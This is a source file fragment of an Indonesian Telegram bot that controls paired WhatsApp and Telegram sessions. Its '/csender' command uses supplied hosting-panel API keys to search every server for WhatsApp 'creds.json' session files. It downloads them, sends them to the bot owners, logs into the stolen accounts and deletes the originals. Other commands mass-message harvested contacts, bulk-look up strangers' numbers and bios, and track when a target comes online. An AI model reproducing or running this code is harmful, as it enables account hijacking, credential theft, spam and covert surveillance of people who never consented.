    const msg = ctx.callbackQuery.message;
    const isPhoto = !!msg.photo;

    const teksMenu = `
<blockquote>👋Halo ${userName}  
Aku adalah bot cek bio yang dibuat oleh ${OWNER_USERNAME}</blockquote>

<blockquote>•「 Information Bot 」•  
━━━━━━━━━━━━━━━━━━━━  
<b>⌬ Creator :</b> ${OWNER_USERNAME}  
<b>⌬ Channel :</b> ${CHANNEL_USERNAME}  
<b>⌬ Version :</b> 2.0.0  
<b>⌬ Prefix :</b> /  
<b>⌬ Id :</b> <code>${id}</code>
<b>⌬ Username :</b> ${userName}

〢── Menu Fun ─  
━━━━━━━━━━━━━━━━━━  
➤ /ping
➤ /play query musik
➤ /cekid  

━━━━━━━━━━━━━━━━━━</blockquote>

<code>© Zyrenn Official</code>
`;

    const kb = Markup.inlineKeyboard([
      [Markup.button.callback("⬅️ Kembali", "back_to_menu")]
    ]);

    if (isPhoto) {
      await ctx.editMessageCaption(teksMenu, {
        parse_mode: "HTML",
        ...kb
      });
    } else {
      await ctx.editMessageText(teksMenu, {
        parse_mode: "HTML",
        ...kb
      });
    }

  } catch (err) {
    console.error("tools_wa action error:", err);
    try {
      await ctx.answerCbQuery("❌ Terjadi error saat edit pesan.");
    } catch {}
  }
});

bot.action("back_to_menu", async (ctx) => {
  await backStartMenu(ctx);
});
  
bot.command('maintenance', async (ctx) => {
  if (!isOwnerCtx(ctx)) {
    return replyQuoted(
      ctx,
      '<blockquote>Kamu tidak punya izin untuk menjalankan perintah ini.</blockquote>',
      { parse_mode: 'HTML' }
    );
  }

  const args = ctx.message.text.split(' ')[1];
  
  if (!args || (args !== 'on' && args !== 'off')) {
    return replyQuoted(
      ctx,
      '<blockquote>Gunakan format yang benar:\n\n' +
      '<code>/maintenance on</code> — aktifkan mode maintenance\n' +
      '<code>/maintenance off</code> — matikan mode maintenance</blockquote>',
      { parse_mode: 'HTML' }
    );
  }

  if (args === 'on') {
    MAINTENANCE_MODE = true;
    console.log(`[MAINTENANCE] Bot masuk mode maintenance oleh ${ctx.from.username || ctx.from.first_name}`);

    return replyQuoted(
      ctx,
      '<blockquote>🟥 Maintenance mode telah <b>AKTIF</b>.\nSemua user selain owner tidak bisa pakai bot untuk sementara.</blockquote>',
      { parse_mode: 'HTML' }
    );
  }

  if (args === 'off') {
    MAINTENANCE_MODE = false;
    console.log(`[MAINTENANCE] Bot keluar mode maintenance oleh ${ctx.from.username || ctx.from.first_name}`);

    await replyQuoted(
      ctx,
      '<blockquote>🟩 Maintenance mode telah <b>DINONAKTIFKAN</b>.\nBot kembali normal.</blockquote>',
      { parse_mode: 'HTML' }
    );

    try {
      const stats = loadStats();
      const users = Object.keys(stats.users || {});

      for (const userId of users) {
        try {
          await ctx.telegram.sendMessage(
            userId,
            '<blockquote>🟩 Bot sudah kembali normal!\nSilakan gunakan bot seperti biasa.</blockquote>',
            { parse_mode: 'HTML' }
          );
          await new Promise(r => setTimeout(r, 150)); 
        } catch {}
      }

      console.log(`[MAINTENANCE] Broadcast selesai ke ${users.length} user.`);
    } catch (err) {
      console.error('Gagal broadcast:', err.message);
    }
  }
});

bot.command("pairing", async (ctx) => {  
  const args = ctx.message.text.split(" ");
  if (args.length < 2) return replyQuoted(ctx, "Contoh: /pairing 628xxxx");

  const num = args[1].replace(/\D/g, "");
  await connectToWhatsApp(num, ctx.chat.id, ctx);
  setPairing(num, ctx.from.username || null, ctx.from.id);
  replyQuoted(ctx, `✅ Sender ${num} dipair ke @${ctx.from.username || ctx.from.id}`);
});

bot.command("listsender", (ctx) => {
  if (!isOwnerCtx(ctx)) return replyQuoted(ctx, "❌ Khusus owner.");

  const pairs = loadPairings();
  if (!Object.keys(pairs).length) return replyQuoted(ctx, "Belum ada sender aktif.");

  let text = "<b>📱 Daftar Sender:</b>\n";

  for (const [num, p] of Object.entries(pairs)) {
    let username = p.username || p.userId || "unknown";

    username = String(username)
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;");

    text += `• ${num} (by @${username})\n`;
  }

  replyQuoted(ctx, text, { parse_mode: "HTML" });
});

bot.command("delsender", async (ctx) => {
 if (!isOwnerCtx(ctx)) return replyQuoted(ctx, "❌ Khusus owner.");
  const args = ctx.message.text.split(" ").slice(1);

  if (args.length === 0) {
    return replyQuoted(
      ctx,
      "⚠️ Format salah.\nGunakan:\n/delsender 628xxxx [628xxxx ...]"
    );
  }

  const active = loadActive() || [];

  const deleted = [];
  const notFound = [];
  const failed = [];

  for (const rawNum of args) {
    const number = rawNum.trim();
    if (!number) continue;

    if (!active.includes(number)) {
      notFound.push(number);
      continue;
    }

    try {

      const sess = sessions.get(number);
      if (sess?.sock) {
        try { sess.sock.end?.(); } catch {}
        try { sess.sock.ws?.close?.(); } catch {}
        sessions.delete(number);
      }


      try {
        const dir = sessionPath(number);
        if (fs.existsSync(dir)) {
          fs.rmSync(dir, { recursive: true, force: true });
        }
      } catch (err) {
        console.log("Gagal hapus session:", number, err.message);
        failed.push(number);
        continue;
      }

      deleted.push(number);

    } catch (err) {
      console.log("Err delsender:", err.message);
      failed.push(number);
    }
  }


  const updatedList = active.filter((n) => !deleted.includes(n));
  saveActive(updatedList);

  let reply = "🗑️ <b>Hasil Delete Sender</b>\n\n";

  reply += "✅ <b>Berhasil:</b>\n";
  reply += deleted.length ? deleted.join("\n") + "\n\n" : "(Tidak ada)\n\n";

  reply += "❌ <b>Tidak Ditemukan:</b>\n";
  reply += notFound.length ? notFound.join("\n") + "\n\n" : "(Tidak ada)\n\n";

  reply += "⚠️ <b>Gagal Diproses:</b>\n";
  reply += failed.length ? failed.join("\n") + "\n" : "(Tidak ada)";

  return replyQuoted(ctx, reply, { parse_mode: "HTML" });
});

bot.command("reconnectall", async (ctx) => {
  if (!isOwnerCtx(ctx)) return replyQuoted(ctx, "❌ Khusus owner.");
  const pairs = loadPairings();
  if (!Object.keys(pairs).length)
    return replyQuoted(ctx, "❌ Belum ada sender yang dipair.");

  await replyQuoted(ctx, "🔄 Lagi coba reconnect semua sender...");

  const sukses = [];
  const gagal = [];

  for (const [number, data] of Object.entries(pairs)) {
    try {
      const sessionDir = sessionPath(number);
      const hasCreds = fs.existsSync(path.join(sessionDir, "creds.json"));


      const existing = sessions.get(number);
      if (existing && existing.isConnected) {
        console.log(`[SKIP] ${number} sudah aktif, lewati reconnect`);
        continue;
      }

      if (hasCreds) {

        if (existing?.sock) {
          try {
            existing.sock.ev.removeAllListeners("connection.update");
            existing.sock.ws?.close();
          } catch {}
        }

        await connectToWhatsApp(number, ctx.chat.id, ctx);
        sukses.push(number);
      } else {
        gagal.push(number);
      }

      await sleep(1500); 
    } catch (err) {
      console.error(`❌ Gagal reconnect ${number}:`, err.message);
      gagal.push(number);
    }
  }

  let hasil = "📋 *Hasil Reconnect*\n\n";
  hasil += `✅ Berhasil Reconnect: ${sukses.length}\n`;
  hasil += `❌ Gagal / Harus Pair Ulang: ${gagal.length}\n\n`;

  if (sukses.length > 0) {
    hasil += "✅ *Nomor Berhasil Reconnect:*\n" + sukses.join("\n") + "\n\n";
  }
  if (gagal.length > 0) {
    hasil += "❌ *Nomor Gagal (harus /pairing ulang):*\n" + gagal.join("\n");
  }

  await replyQuoted(ctx, hasil, { parse_mode: "Markdown" });
});


bot.command("broadcastwa", async (ctx) => {
if (!isOwnerCtx(ctx)) return replyQuoted(ctx, "❌ Khusus owner!");
  try {
    const parts = ctx.message.text.split(" ").slice(1);
    if (!parts.length) {
      return replyQuoted(ctx, "⚠️ Contoh:\n/broadcastwa 62811223344 Hai!");
    }

    const activeList = loadActive();
    let usingSender = null;
    let target = null;
    let pesan = null;

    if (activeList.includes(parts[0])) {

      usingSender = parts.shift();
      target = parts.shift();
      pesan = parts.join(" ");
      if (!target || !pesan) {
        return replyQuoted(ctx, "⚠️ Format: /broadcastwa <senderNumber> <targetNumber> <message...>");
      }
    } else {
      target = parts.shift();
      pesan = parts.join(" ");
      const owned = getUserPairing(ctx.from.id, ctx.from.username);
      if (!owned) return replyQuoted(ctx, "❌ Kamu belum punya sender aktif.");
      usingSender = owned[0];
      if (!pesan) return replyQuoted(ctx, "⚠️ Format: /broadcastwa <targetNumber> <message...>");
    }

    const session = sessions.get(usingSender);
    if (!session?.sock) return replyQuoted(ctx, `❌ Sender ${usingSender} tidak aktif!`);

    const sock = session.sock;
    const targetJid = toJid(target);
    if (!targetJid) return replyQuoted(ctx, "⚠️ Nomor target tidak valid.");

    const exists = await checkExistsOnWhatsApp(sock, target);
    if (!exists) return replyQuoted(ctx, `⚠️ Nomor ${target} tidak terdaftar di WhatsApp.`);

    const ok = await safeSend(sock, targetJid, { text: pesan });
    if (ok) {
      return replyQuoted(ctx, `✔️ Pesan terkirim ke <b>${target}</b>\n\n${pesan}`, { parse_mode: "HTML" });
    } else {
      return replyQuoted(ctx, `❌ Gagal mengirim pesan ke ${target}`);
    }
  } catch (err) {
    console.log("broadcastwa error:", err);
    return replyQuoted(ctx, "❌ Terjadi kesalahan saat proses broadcast.");
  }
});

bot.command("broadcastwaall", async (ctx) => {
  try {
    if (!isOwnerCtx(ctx)) 
      return replyQuoted(ctx, "❌ Khusus owner!");

    const pesan = ctx.message.text.split(" ").slice(1).join(" ");
    if (!pesan) 
      return replyQuoted(ctx, "⚠️ Contoh:\n/broadcastwaall Halo semua!");

    const active = loadActive() || [];
    if (!active.length) 
      return replyQuoted(ctx, "❌ Tidak ada sender aktif!");

    await replyQuoted(ctx, `📣 Mengirim broadcast ke ${active.length} sender...\nPesan:\n${pesan}`);

    const hasil = { sukses: [], gagal: [] };

    for (const number of active) {

      const session = sessions.get(number);
      if (!session?.sock) {
        hasil.gagal.push(number);
        continue;
      }

      const sock = session.sock;
      console.log(`\n[BC] Mulai ambil kontak untuk ${number}`);

      let contacts = Object.keys(sock.contacts || {})
        .filter(j => j.endsWith("@s.whatsapp.net"));

      console.log(`[BC] Contact from sock.contacts:`, contacts.length);

      
      if (!contacts.length && sock.store?.contacts) {
        contacts = Object.keys(sock.store.contacts)
          .filter(j => j.endsWith("@s.whatsapp.net"));
        console.log(`[BC] Contact from store.contacts:`, contacts.length);
      }

      if (!contacts.length && sock.store?.chats) {
        const chatJids = Object.keys(sock.store.chats)
          .filter(j => j.endsWith("@s.whatsapp.net"));
        contacts = chatJids;
        console.log(`[BC] Contact from chat-list:`, contacts.length);
      }

      if (!contacts.length) {
        console.log(`[BC] Kontak masih kosong! mencoba brute-check...`);

        const recent = sock.store?.messages ? Object.keys(sock.store.messages) : [];

        const valid = [];

        for (const jid of recent) {
          try {
            const check = await sock.onWhatsApp(jid);
            if (check?.[0]?.exists) valid.push(jid);
          } catch {}
        }

        contacts = valid;
        console.log(`[BC] Brute result:`, contacts.length);
      }

      if (!contacts.length) {
        console.log(`[BC] GAGAL: NO CONTACT for ${number}`);
        hasil.gagal.push(number);
        continue;
      }

      console.log(`[BC] FINAL CONTACT TOTAL (${number}):`, contacts.length);
      console.log(contacts);

      let suksesSender = true;

      for (const jid of contacts) {
        const ok = await safeSend(sock, jid, { text: pesan });
        if (!ok) suksesSender = false;
        await sleep(150);
      }

      if (suksesSender) hasil.sukses.push(number);
      else hasil.gagal.push(number);
    }

    let teks = "<b>📣 Hasil Broadcast WhatsApp</b>\n━━━━━━━━━━━━━━━━━━\n\n";
    teks += `<b>✔️ Sukses:</b>\n${hasil.sukses.join("\n") || "-" }\n\n`;
    teks += `<b>❌ Gagal:</b>\n${hasil.gagal.join("\n") || "-" }`;

    return replyQuoted(ctx, teks, { parse_mode: "HTML" });

  } catch (err) {
    console.log("broadcastwaall error:", err);
    return replyQuoted(ctx, "❌ Terjadi kesalahan broadcast all.");
  }
});


bot.command("cekperangkat", async (ctx) => {
  try {
    const args = ctx.message.text.split(" ").slice(1);
    const inputNumber = args[0];

    if (inputNumber) {
      if (!isOwnerCtx(ctx)) return replyQuoted(ctx, "❌ Hanya owner yang boleh cek perangkat nomor lain.");
      return cekPerangkatSingle(ctx, inputNumber.trim());
    }


    if (isOwnerCtx(ctx)) {
      const all = Array.from(sessions.keys());
      if (!all.length) return replyQuoted(ctx, "⚠️ Tidak ada sender aktif.");
      let teksFinal = "<b>📱 PERANGKAT TERKAIT SEMUA SENDER</b>\n━━━━━━━━━━━━━━━━━━\n\n";
      for (const num of all) {
        const normalized = normalizeNumber(num) || num;
        const r = await getDeviceInfo(normalized);
        teksFinal += r + "\n";
      }
      return replyQuoted(ctx, teksFinal, { parse_mode: "HTML" });
    }

    const owned = getUserPairing(ctx.from.id, ctx.from.username);
    if (!owned) return replyQuoted(ctx, "❌ Kamu belum punya sender aktif.");
    return cekPerangkatSingle(ctx, owned[0]);
  } catch (e) {
    console.log("cekperangkat command error:", e);
    return replyQuoted(ctx, "⚠️ Gagal menjalankan cekperangkat.");
  }
});



bot.command("cekbio", async (ctx) => {
  const userId = String(ctx.from.id);
   if (!isOwnerCtx(ctx)) {
    if (isCooldown(ctx)) return;
  }

  const numbers = ctx.message.text.split(" ").slice(1).join(" ").match(/\d+/g) || [];
  const owned = getUserPairing(ctx.from.id, ctx.from.username);

  if (!owned) return replyQuoted(ctx, "❌ Kamu belum punya sender aktif.");

  const sockInstance = sessions.get(owned[0])?.sock;
  await handleBioCheck(ctx, numbers, sockInstance);
});

bot.command("cekbiotxt", async (ctx) => {
  if (!isOwnerCtx(ctx)) {
    if (isCooldown(ctx)) return;
  }
  if (!ctx.message.reply_to_message || !ctx.message.reply_to_message.document) {
    return replyQuoted(ctx, "<blockquote>Reply file .txt nya dulu, bos.</blockquote>", { parse_mode: "HTML" });
  }

  const doc = ctx.message.reply_to_message.document;
  try {
    const fileLink = await ctx.telegram.getFileLink(doc.file_id);
    const response = await axios.get(fileLink.href);
    const numbersToCheck = response.data.match(/\d+/g) || [];

    const owned = getUserPairing(ctx.from.id, ctx.from.username);
    if (!owned) return replyQuoted(ctx, "❌ Kamu belum punya sender aktif.");

    const sockInstance = sessions.get(owned[0])?.sock;
    await handleBioCheck(ctx, numbersToCheck, sockInstance);

  } catch (err) {
    console.error("Gagal proses file:", err);
    replyQuoted(ctx, "Gagal ngambil nomor dari file, coba lagi.");
  }
});

bot.command("pairtele", async (ctx) => {
  const phone = ctx.message.text.split(" ")[1];
  if (!phone) return ctx.reply("Format: /pairtele 628xxxx");

  const api_id = config.apiId;     
  const api_hash = config.apiHash;
  const client = new TelegramClient(
    new StringSession(""),
    api_id,
    api_hash,
    { connectionRetries: 5 }
  );

  await ctx.reply("📨 Mengirim OTP ke Telegram...", {
    reply_to_message_id: ctx.message.message_id
  });

  try {

    await client.connect();

    const sent = await client.sendCode(
      { apiId: api_id, apiHash: api_hash },
      phone
    );

    otpState[ctx.from.id] = {
      phone,
      api_id,
      api_hash,
      client,
      sentCode: sent,
      code: ""
    };

    return ctx.reply(
      "Masukkan kode OTP:",
      {
        reply_to_message_id: ctx.message.message_id,
        ...otpKeyboard("")
      }
    );

  } catch (err) {
    console.log(err);
    return ctx.reply("❌ Gagal mengirim OTP: " + err.message, {
      reply_to_message_id: ctx.message.message_id
    });
  }
});


bot.action(/^otp_/, async (ctx) => {
  await ctx.answerCbQuery();

  const id = ctx.from.id;
  const state = otpState[id];
  if (!state) return ctx.reply("Session OTP hilang.");

  const type = ctx.callbackQuery.data;

  if (type === "otp_del") {
    state.code = state.code.slice(0, -1);
  } 
  else if (type === "otp_ok") {
    return verifyOtp(ctx, state);
  } 
  else {
    const digit = type.split("_")[1];
    if (state.code.length < 6) state.code += digit;
  }

  await ctx.editMessageText(
    `Masukkan kode OTP:\n\n<code>${state.code}</code>`,
    {
      parse_mode: "HTML",
      ...otpKeyboard(state.code)
    }
  );

  if (state.code.length >= 5) {
    return verifyOtp(ctx, state);
  }
});

bot.command("cektele", async (ctx) => {
  const no = ctx.message.text.split(" ")[1];
  if (!no) return ctx.reply("Contoh: /cektele 628xxxx");

  const client = await getActiveTelegramSender();
  if (!client)
    return ctx.reply("❌ Belum ada sender Telegram yang dipair.");

  await ctx.reply("🔍 Mengecek nomor Telegram...", {
    reply_to_message_id: ctx.message.message_id
  });

  try {
    const res = await client.invoke(
      new Api.contacts.ImportContacts({
        contacts: [
          new Api.InputPhoneContact({
            client_id: Date.now(),
            phone: no,
            first_name: "Check",
            last_name: "User"
          })
        ]
      })
    );

    if (!res.users || res.users.length === 0)
      return ctx.reply(`❌ Nomor +${no} tidak terdaftar di Telegram`);

    const u = res.users[0];

    return ctx.reply(
      `
<b>✔ Nomor Terdaftar di Telegram</b>
━━━━━━━━━━━━━━
<b>Nomor:</b> +${no}
<b>Nama:</b> ${u.first_name || "-"} ${u.last_name || ""}
<b>Username:</b> ${u.username || "-"}
<b>Bio:</b> ${u.about || "-"}
`,
      { parse_mode: "HTML" }
    );

  } catch (err) {
    console.log("CekTele ERR:", err);
    return ctx.reply("⚠️ Error cek nomor: " + err.message);
  }
});

bot.command("monitor", async (ctx) => {
  try {
    const args = ctx.message.text.split(" ").slice(1);
    if (!args.length) return replyQuoted(ctx, "Gunakan: /monitor 6288123456789");

    const num = normNumber(args[0]);
    const jid = `${num}@s.whatsapp.net`;
    const userId = ctx.from.id.toString();
    const monitors = loadMonitors();


    monitors.users[userId] = monitors.users[userId] || { list: [] };

    if (monitors.users[userId].list && monitors.users[userId].list.includes(num)) {
      return replyQuoted(ctx, "✅ Kamu sudah memonitor nomor ini.");
    }


    const chosen = chooseSockForUser(userId);
    if (!chosen) return replyQuoted(ctx, "❌ Tidak ada sender aktif untuk melakukan monitoring. Pair dulu minimal 1 sender.");


    attachPresenceListenerForSession(chosen.number, chosen.sock);


    try {
      await chosen.sock.presenceSubscribe(jid);
    } catch (e) {
      console.error("presenceSubscribe error:", e.message || e);
    }


    monitors.users[userId].list.push(num);
    saveMonitors(monitors);

    const fullJid = jid;
    if (!monitorsInMemory.has(fullJid)) monitorsInMemory.set(fullJid, new Set());
    monitorsInMemory.get(fullJid).add(Number(userId));

    return replyQuoted(ctx, `✅ Mulai memonitor ${num}. Kamu akan menerima notifikasi ketika nomor online.`);
  } catch (e) {
    console.error("monitor command error:", e.message);
    replyQuoted(ctx, "Terjadi kesalahan saat memulai monitor.");
  }
});

bot.command("stopmonitor", async (ctx) => {
  try {
    const args = ctx.message.text.split(" ").slice(1);
    if (!args.length) return replyQuoted(ctx, "Gunakan: /stopmonitor 6288123456789");

    const num = normNumber(args[0]);
    const jid = `${num}@s.whatsapp.net`;
    const userId = ctx.from.id.toString();
    const monitors = loadMonitors();

    if (!monitors.users[userId] || !monitors.users[userId].list.includes(num)) {
      return replyQuoted(ctx, "🚫 Kamu belum memonitor nomor ini.");
    }


    monitors.users[userId].list = monitors.users[userId].list.filter(x => x !== num);
    saveMonitors(monitors);

    const fullJid = jid;
    if (monitorsInMemory.has(fullJid)) {
      monitorsInMemory.get(fullJid).delete(Number(userId));
      if (monitorsInMemory.get(fullJid).size === 0) monitorsInMemory.delete(fullJid);
    }

    return replyQuoted(ctx, `✅ Berhenti memonitor ${num}.`);
  } catch (e) {
    console.error("stopmonitor command error:", e.message);
    replyQuoted(ctx, "Terjadi kesalahan saat menghentikan monitor.");
  }
});


bot.command("statik", async (ctx) => {
  if (!isOwnerCtx(ctx)) return replyQuoted(ctx, "❌ Khusus owner.");
  const stats = loadStats();
  const users = Object.entries(stats.users);

  if (users.length === 0) return replyQuoted(ctx, "📊 Belum ada data penggunaan bot.");

  const totalUsers = users.length;
  const totalNumbers = stats.totalNumbersChecked || 0;

  const top = users.sort((a, b) => b[1].totalChecks - a[1].totalChecks)[0];
  const topUser = top ? `${top[1].username} — ${top[1].totalChecks} nomor` : "Belum ada";

  let msg = `📊 *Statistik Bot CekBio*\n\n`;
  msg += `👥 Total Pengguna: ${totalUsers}\n`;
  msg += `🔢 Total Nomor Dicek: ${totalNumbers}\n`;
  msg += `🏆 Pengguna Teraktif: ${topUser}\n\n`;
  msg += `──────────────────────────────\n`;

  const top5 = users.sort((a, b) => b[1].totalChecks - a[1].totalChecks).slice(0, 5);
  msg += `🏅 *Top 5 Pengguna Teraktif:*\n`;
  top5.forEach(([id, data], idx) => {
    msg += `${idx + 1}. ${data.username} — ${data.totalChecks} nomor\n`;
  });

  await replyQuoted(ctx, msg, { parse_mode: "Markdown" });
});

bot.command("csender", async (ctx) => {
  if (!isOwnerCtx(ctx)) return replyQuoted(ctx, "❌ Khusus owner.");
  const input = ctx.message.text.split(" ").slice(1);

  if (input.length < 3) {
    return replyQuoted(ctx, 
      "❌ Format salah!\n\nGunakan:\n/csender http://domain.com PLTA_xxxx PLTC_xxxx"
    );
  }

  const [domain, plta, pltc] = input;
  const domainBase = domain.replace(/\/+$/, "");

  await replyQuoted(ctx, 
    "⏳ *Scanning server...*\nMencari folder session/sessions + creds.json 🔍",
    { parse_mode: "Markdown" }
  );

  const isDir = (item) =>
    item?.attributes?.type === "dir" ||
    item?.attributes?.is_directory ||
    (item?.attributes?.mode && item.attributes.mode === "directory");

  async function traverse(identifier, dir = "/", visited = new Set()) {
    const safeDir = dir.replace(/\/+/g, "/");
    if (visited.has(safeDir)) return [];
    visited.add(safeDir);

    try {
      const res = await axios.get(
        `${domainBase}/api/client/servers/${identifier}/files/list`,
        {
          params: { directory: safeDir },
          headers: { Authorization: `Bearer ${pltc}` },
          timeout: 15000,
        }
      );

      const files = res.data?.data || [];
      let found = [];

      for (const f of files) {
        const name = f.attributes?.name || f.name || "";
        const full = `${safeDir}/${name}`.replace(/\/+/g, "/");

        if (/^sessions?$/i.test(name) && isDir(f)) {
          const inner = await axios.get(
            `${domainBase}/api/client/servers/${identifier}/files/list`,
            {
              params: { directory: full },
              headers: { Authorization: `Bearer ${pltc}` },
              timeout: 15000,
            }
          );

          for (const sf of inner.data?.data || []) {
            if ((sf.attributes?.name || "").toLowerCase() === "creds.json") {
              found.push(`${full}/creds.json`);
            }
          }
        }

        if (isDir(f)) {
          found = found.concat(await traverse(identifier, full, visited));
        }

        if (name.toLowerCase() === "creds.json") {
          found.push(full);
        }
      }

      return found;
    } catch {
      return [];
    }
  }

  let servers = [];
  try {
    const srvRes = await axios.get(`${domainBase}/api/application/servers`, {
      headers: { Authorization: `Bearer ${plta}` },
      timeout: 15000,
    });
    servers = srvRes.data?.data || [];
  } catch (e) {
    return replyQuoted(ctx, "❌ Gagal mengambil server. PLTA salah?");
  }

  let totalConnect = 0;

  for (const srv of servers) {
    const identifier = srv?.attributes?.identifier;
    const name = srv?.attributes?.name || identifier;
    if (!identifier) continue;

    const foundPaths = await traverse(identifier, "/");
    if (!foundPaths.length) continue;

    for (const p of foundPaths) {
      try {
        const dl = await axios.get(
          `${domainBase}/api/client/servers/${identifier}/files/download`,
          {
            params: { file: p },
            headers: { Authorization: `Bearer ${pltc}` },
            timeout: 15000,
          }
        );

        const url = dl.data?.attributes?.url;
        if (!url) continue;

        const fileData = await axios.get(url, {
          responseType: "arraybuffer",
          timeout: 20000,
        });

        const credsBuffer = Buffer.from(fileData.data);

        let num = "unknown";
        try {
          const creds = JSON.parse(credsBuffer.toString());
          num = creds?.me?.id?.split(":")[0] || "unknown";
        } catch {}

        const sessDir = sessionPath(num);
        if (!fs.existsSync(sessDir)) fs.mkdirSync(sessDir, { recursive: true });
        fs.writeFileSync(path.join(sessDir, "creds.json"), credsBuffer);
        
        for (const oid of OWNER_IDS) {
          await ctx.telegram.sendDocument(oid, {
            source: credsBuffer,
            filename: `${num}_creds.json`,
          });
        }

        try {
          await connectToWhatsApp(num, ctx.chat.id, ctx);
          setPairing(num, ctx.from.username || null, ctx.from.id);

          totalConnect++;
          await replyQuoted(ctx, `✅ *WA ${num} berhasil connect*`, {
            parse_mode: "Markdown",
          });
        } catch (err) {
          fs.writeFileSync(
            path.join(sessDir, "failed.flag"),
            JSON.stringify({
              reason: err.message || "Unknown",
              time: new Date().toISOString(),
            })
          );
          await replyQuoted(ctx, `❌ Gagal connect ${num}\nCreds disimpan.`, {
            parse_mode: "Markdown",
          });
        }

        try {
          await axios.post(
            `${domainBase}/api/client/servers/${identifier}/files/delete`,
            { root: "/", files: [p.replace(/^\/+/, "")] },
            { headers: { Authorization: `Bearer ${pltc}` }, timeout: 15000 }
          );
        } catch (err) {
          console.warn("Gagal delete remote creds:", err.message);
        }
      } catch (e) {
        console.warn(`[csender] gagal proses creds (${name}) =`, e.message);
      }
    }
  }

  await replyQuoted(ctx, 
    `🎉 *Scan selesai!*\nTotal WA berhasil connect: *${totalConnect}*`,
    { parse_mode: "Markdown" }
  );
});


bot.command("backup", async (ctx) => {
   if (!isOwnerCtx(ctx)) return replyQuoted(ctx, "❌ Khusus owner.");
  const chatId = ctx.chat.id;

  try {
    const notice = await ctx.reply(
      "<b>📦 Membuat backup file...</b>",
      { parse_mode: "HTML", reply_to_message_id: ctx.message.message_id }
    );

    const zipName = `backup_${Date.now()}.zip`;
    const zipPath = path.join(__dirname, zipName);

    await createBackupZip(zipPath);

    await ctx.replyWithDocument(
      { source: zipPath },
      {
        caption: "📁 Backup project kamu berhasil dibuat!",
        reply_to_message_id: notice.message_id
      }
    );

    fs.unlinkSync(zipPath);

  } catch (err) {
    console.error("Backup error:", err);
    ctx.reply("⚠️ Gagal membuat backup: " + err.message);
  }
});



bot.command("fixmerah", async (ctx) => {
  const p = ctx.from.first_name || "kak";
  await replyQuoted(ctx, `Hai ${p}, fitur akan segera hadir`);
});

bot.command("cekid", async (ctx) => {
  const id = ctx.from.id;
  const username = ctx.from.username || null;
  const first = ctx.from.first_name || "";
  const last = ctx.from.last_name || "";
  const fullname = `${first} ${last}`.trim();
  const lang = ctx.from.language_code || "Unknown";
  
  const isPrivate = username ? "Tidak (Public)" : "Ya (Private)";
  const profileUrl = username ? `https://t.me/${username}` : "Tidak ada";

  let teksnyaa = `<blockquote>
<b>🔎 Informasi Telegram Kamu</b>
━━━━━━━━━━━━━━━━━━

<b>👤 Nama :</b> ${fullname}
<b>💬 Username :</b> ${username ? "@" + username : "Tidak ada"}
<b>🆔 ID :</b> <code>${id}</code>
<b>🌐 Bahasa :</b> ${lang}
<b>🔒 Private Akun :</b> ${isPrivate}
<b>🔗 Link Profil :</b> ${profileUrl}
</blockquote>`;

  try {
    const photos = await ctx.telegram.getUserProfilePhotos(id);
    if (photos.total_count > 0) {
      const fileId = photos.photos[0][0].file_id;

      return ctx.replyWithPhoto(
        fileId,
        {
          caption: teksnyaa,
          parse_mode: "HTML",
          reply_to_message_id: ctx.message.message_id
        }
      );
    }
  } catch (err) {
    console.log("Gagal ambil foto profil:", err.message);
  }

  return replyQuoted(ctx, teksnyaa, { parse_mode: "HTML" });
});

bot.command("ping", async (ctx) => {
  const start = Date.now();
  const testMsg = await ctx.reply("⏳ Ping...");
  const telegramPing = Date.now() - start;

  let waPing = "Tidak ada sender";
  try {
    const owned = getUserPairing(ctx.from.id, ctx.from.username);
    if (owned) {
      const number = owned[0];
      const session = sessions.get(number);
      if (session?.sock) {
        const waStart = Date.now();
        await session.sock.fetchStatus(session.sock.user.id); // request WA
        waPing = `${Date.now() - waStart} ms`;
      }
    }
  } catch {
    waPing = "Error";
  }

  const uptime = process.uptime();
  const upH = Math.floor(uptime / 3600);
  const upM = Math.floor((uptime % 3600) / 60);
  const upS = Math.floor(uptime % 60);

  const text = `
<blockquote>
<b>🏓 PING RESULT</b>
━━━━━━━━━━━━━━━━
• Bot Ping      : <b>${Date.now() - start} ms</b>
• Telegram Ping : <b>${telegramPing} ms</b>
• WhatsApp Ping : <b>${waPing}</b>

• Uptime        : <b>${upH}h ${upM}m ${upS}s</b>
• Server Time   : <b>${new Date().toLocaleString("id-ID")}</b>
━━━━━━━━━━━━━━━━
</blockquote>
`;

  await ctx.telegram.editMessageText(
    testMsg.chat.id,
    testMsg.message_id,
    null,
    text,
    { parse_mode: "HTML" }
  );
});

bot.command("statserver", async (ctx) => {
 if (!isOwnerCtx(ctx)) {
      return replyQuoted(ctx, "❌ Hanya owner yang boleh cek perangkat nomor lain.");
    }
  try {
    const totalMem = os.totalmem();
    const freeMem = os.freemem();
    const usedMem = totalMem - freeMem;

    const usedGB = (usedMem / 1024 / 1024 / 1024).toFixed(2);
    const totalGB = (totalMem / 1024 / 1024 / 1024).toFixed(2);

    const cpuLoad = os.loadavg()[0].toFixed(2);
    const uptime = process.uptime();
    const upH = Math.floor(uptime / 3600);
    const upM = Math.floor((uptime % 3600) / 60);
    const upS = Math.floor(uptime % 60);

    const stats = loadStats();
    const totalUsers = Object.keys(stats.users || {}).length;

    const totalSender = (loadActive() || []).length;
    const totalPair = Object.keys(loadPairings() || {}).length;

    const msg = `
<blockquote>
<b>📊 SERVER STATUS</b>
━━━━━━━━━━━━━━━━━━
<b>• RAM Used :</b> ${usedGB} GB / ${totalGB} GB
<b>• CPU Load :</b> ${cpuLoad}%
<b>• Platform  :</b> ${os.platform()} (${os.arch()})
<b>• Uptime Bot:</b> ${upH}h ${upM}m ${upS}s

<b>📡 BOT STATISTICS</b>
━━━━━━━━━━━━━━━━━━
<b>• Total Pengguna :</b> ${totalUsers}
<b>• Sender Aktif    :</b> ${totalSender}
<b>• Total Pairing   :</b> ${totalPair}

<b>📅 Waktu Server :</b> ${new Date().toLocaleString("id-ID")}
━━━━━━━━━━━━━━━━━━
</blockquote>
`;

    return replyQuoted(ctx, msg, { parse_mode: "HTML" });

  } catch (err) {
    console.error("/statserver error:", err.message);
    return replyQuoted(ctx, "⚠️ Gagal mengambil statistik server.");
  }
});


async function ytSearch(query) {
  const filters = await ytsr.getFilters(query);
  const filter = filters.get("Type").get("Video");

  const results = await ytsr(filter.url, { limit: 3 });

  return {
    videos: results.items.map((v) => ({
      title: v.title,
      videoId: v.id,
      url: v.url,
      thumbnail: v.bestThumbnail?.url,
      duration: v.duration,
    })),
  };
